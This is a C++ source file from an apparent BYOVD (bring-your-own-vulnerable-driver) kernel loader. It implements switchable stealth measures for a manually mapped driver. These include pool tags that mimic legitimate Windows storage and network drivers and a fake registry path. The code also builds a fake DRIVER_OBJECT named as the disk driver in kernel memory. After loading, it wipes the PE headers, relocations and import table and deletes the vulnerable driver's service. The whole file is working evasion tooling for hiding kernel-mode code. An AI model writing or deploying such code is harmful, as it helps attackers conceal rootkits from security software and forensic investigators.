// stealth.cpp — Six independently-switchable stealth measures.
// See stealth.hpp for order contract and usage.

#define NOMINMAX
#include "stealth.hpp"
#include "primitive.hpp"
#include <windows.h>
#include <cstring>
#include <sstream>
#include <vector>
#include <iostream>

namespace byovd {

// ----------------------------------------------------------------
// StealthConfig helpers
// ----------------------------------------------------------------
StealthConfig StealthConfig::from_string(const char* s) {
    StealthConfig cfg;
    if (!s || !*s) return cfg;
    std::string str(s);
    if (str == "none") return cfg;
    if (str == "all")  { cfg.flags = StealthFlags::ALL; return cfg; }

    uint32_t f = 0;
    std::istringstream ss(str);
    std::string tok;
    while (std::getline(ss, tok, ',')) {
        if      (tok == "headers")   f |= static_cast<uint32_t>(StealthFlags::HEADERS);
        else if (tok == "free")      f |= static_cast<uint32_t>(StealthFlags::FREE);
        else if (tok == "tag")       f |= static_cast<uint32_t>(StealthFlags::TAG);
        else if (tok == "regpath")   f |= static_cast<uint32_t>(StealthFlags::REGPATH);
        else if (tok == "driverobj") f |= static_cast<uint32_t>(StealthFlags::DRIVEROBJ);
        else if (tok == "cleanup")   f |= static_cast<uint32_t>(StealthFlags::CLEANUP);
        else std::cerr << "[stealth] Unknown flag ignored: " << tok << "\n";
    }
    cfg.flags = static_cast<StealthFlags>(f);
    return cfg;
}

uint32_t StealthConfig::alloc_tag() const {
    if (!is_set(StealthFlags::TAG)) return 'dVYB'; // DEFAULT_TAG

    // Tags that exist in real Windows components and blend with network/storage drivers.
    // Rotate by tick count so each run picks a different one.
    static constexpr uint32_t BENIGN[] = {
        'PnoC',  // COnP  — ndis connection pool
        '  tS',  // St    — storport
        'erpS',  // Spre  — spooler / ndis
        'ltRN',  // NRtl  — netio/NDIS RTL
    };
    return BENIGN[(GetTickCount64() >> 2) & 3];
}

// ----------------------------------------------------------------
// Pre-entry: fake DriverRegistryPath
// ----------------------------------------------------------------
std::wstring stealth_make_regpath(const StealthConfig& cfg) {
    if (!cfg.is_set(StealthFlags::REGPATH))
        return {};

    static const wchar_t* PATHS[] = {
        L"\\REGISTRY\\MACHINE\\SYSTEM\\CurrentControlSet\\Services\\disk",
        L"\\REGISTRY\\MACHINE\\SYSTEM\\CurrentControlSet\\Services\\storport",
        L"\\REGISTRY\\MACHINE\\SYSTEM\\CurrentControlSet\\Services\\ataport",
        L"\\REGISTRY\\MACHINE\\SYSTEM\\CurrentControlSet\\Services\\stornvme",
    };
    return PATHS[(GetTickCount64() >> 3) & 3];
}

// ----------------------------------------------------------------
// Pre-entry: minimal fake DRIVER_OBJECT in kernel pool
//
// DRIVER_OBJECT layout (x64, partial):
//   +0x00  CSHORT  Type           = 4 (DriverObject)
//   +0x02  CSHORT  Size           = sizeof(DRIVER_OBJECT) = 0x150
//   +0x08  DEVICE_OBJECT* DeviceObject = nullptr
//   +0x10  ULONG  Flags           = DRVO_INITIALIZED
//   +0x28  UNICODE_STRING DriverName (Length, MaxLen, Buffer)
//   ... (we zero the rest)
// We allocate an extra 128 bytes after the struct for the name buffer.
// ----------------------------------------------------------------
static constexpr size_t DRIVER_OBJECT_SIZE = 0x150;

uint64_t stealth_alloc_driver_object(IPrimitive& prim, const StealthConfig& cfg) {
    if (!cfg.is_set(StealthFlags::DRIVEROBJ)) return 0;

    // The fake name we'll store (chosen to look like a system component)
    static const wchar_t FAKE_NAME[] = L"\\Driver\\disk";
    constexpr size_t NAME_BYTES = sizeof(FAKE_NAME) - sizeof(wchar_t); // no null
    constexpr size_t ALLOC_SZ   = DRIVER_OBJECT_SIZE + NAME_BYTES + 16;

    uint64_t kva = prim.alloc_kernel(ALLOC_SZ, cfg.alloc_tag());
    if (!kva) {
        std::cerr << "[stealth] alloc driver_object failed: " << prim.last_error() << "\n";
        return 0;
    }

    // Build the in-process representation
    std::vector<uint8_t> buf(ALLOC_SZ, 0);

    // Type = 4, Size = 0x150
    *reinterpret_cast<uint16_t*>(buf.data() + 0x00) = 4;
    *reinterpret_cast<uint16_t*>(buf.data() + 0x02) = 0x150;
    // Flags: DRVO_INITIALIZED = 0x0010
    *reinterpret_cast<uint32_t*>(buf.data() + 0x10) = 0x0010;
    // DriverName UNICODE_STRING at offset 0x28:
    //   Length (2), MaxLength (2), padding (4), Buffer (8)
    uint16_t name_len = static_cast<uint16_t>(NAME_BYTES);
    uint64_t name_buf_kva = kva + DRIVER_OBJECT_SIZE + 8; // aligned
    *reinterpret_cast<uint16_t*>(buf.data() + 0x28) = name_len;
    *reinterpret_cast<uint16_t*>(buf.data() + 0x2A) = name_len + 2;
    *reinterpret_cast<uint64_t*>(buf.data() + 0x30) = name_buf_kva;

    // Write the driver name into the buffer tail
    std::memcpy(buf.data() + DRIVER_OBJECT_SIZE + 8, FAKE_NAME, NAME_BYTES);

    if (!prim.write_kernel(kva, buf.data(), ALLOC_SZ)) {
        std::cerr << "[stealth] write driver_object failed: " << prim.last_error() << "\n";
        prim.free_kernel(kva, cfg.alloc_tag());
        return 0;
    }

    std::cout << "[stealth] Fake DRIVER_OBJECT @ 0x" << std::hex << kva << std::dec << "\n";
    return kva;
}

// ----------------------------------------------------------------
// Post-entry cleanup
// ----------------------------------------------------------------
static void stop_delete_service(const wchar_t* svc_name) {
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceW(scm, svc_name, SERVICE_ALL_ACCESS);
    if (svc) {
        SERVICE_STATUS ss{};
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DWORD waited = 0;
        while (ss.dwCurrentState != SERVICE_STOPPED && waited < 3000) {
            Sleep(50); waited += 50;
            QueryServiceStatus(svc, &ss);
        }
        DeleteService(svc);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
}

static void zero_range(IPrimitive& prim, uint64_t kva, uint32_t size) {
    if (!kva || !size) return;
    // Write in 4KB chunks to avoid oversized single kernel writes
    std::vector<uint8_t> zeros(std::min<uint32_t>(size, 0x1000), 0);
    for (uint32_t off = 0; off < size; off += static_cast<uint32_t>(zeros.size())) {
        uint32_t chunk = std::min<uint32_t>(static_cast<uint32_t>(zeros.size()), size - off);
        prim.write_kernel(kva + off, zeros.data(), chunk);
    }
}

void stealth_post_entry(IPrimitive& prim,
                        uint64_t kbase,
                        uint32_t headers_size,
                        uint64_t reloc_kva,  uint32_t reloc_size,
                        uint64_t iat_kva,    uint32_t iat_size,
                        const wchar_t*  svc_name,
                        const StealthConfig& cfg) {
    // 1. CLEANUP: zero reloc + IAT sections first (while header is still readable)
    if (cfg.is_set(StealthFlags::CLEANUP)) {
        zero_range(prim, reloc_kva, reloc_size);
        zero_range(prim, iat_kva,   iat_size);
        std::cout << "[stealth] CLEANUP: zeroed reloc(" << reloc_size
                  << "B) + IAT(" << iat_size << "B)\n";
    }

    // 2. HEADERS: null MZ/PE/section-table (do this AFTER CLEANUP so section info is used)
    if (cfg.is_set(StealthFlags::HEADERS) && headers_size > 0) {
        zero_range(prim, kbase, headers_size);
        std::cout << "[stealth] HEADERS: zeroed " << headers_size << "B PE header\n";
    }

    // 3. FREE: stop + delete primitive driver service
    if (cfg.is_set(StealthFlags::FREE) && svc_name && *svc_name) {
        stop_delete_service(svc_name);
        std::cout << "[stealth] FREE: stopped+deleted service\n";
    }
}

} // namespace byovd
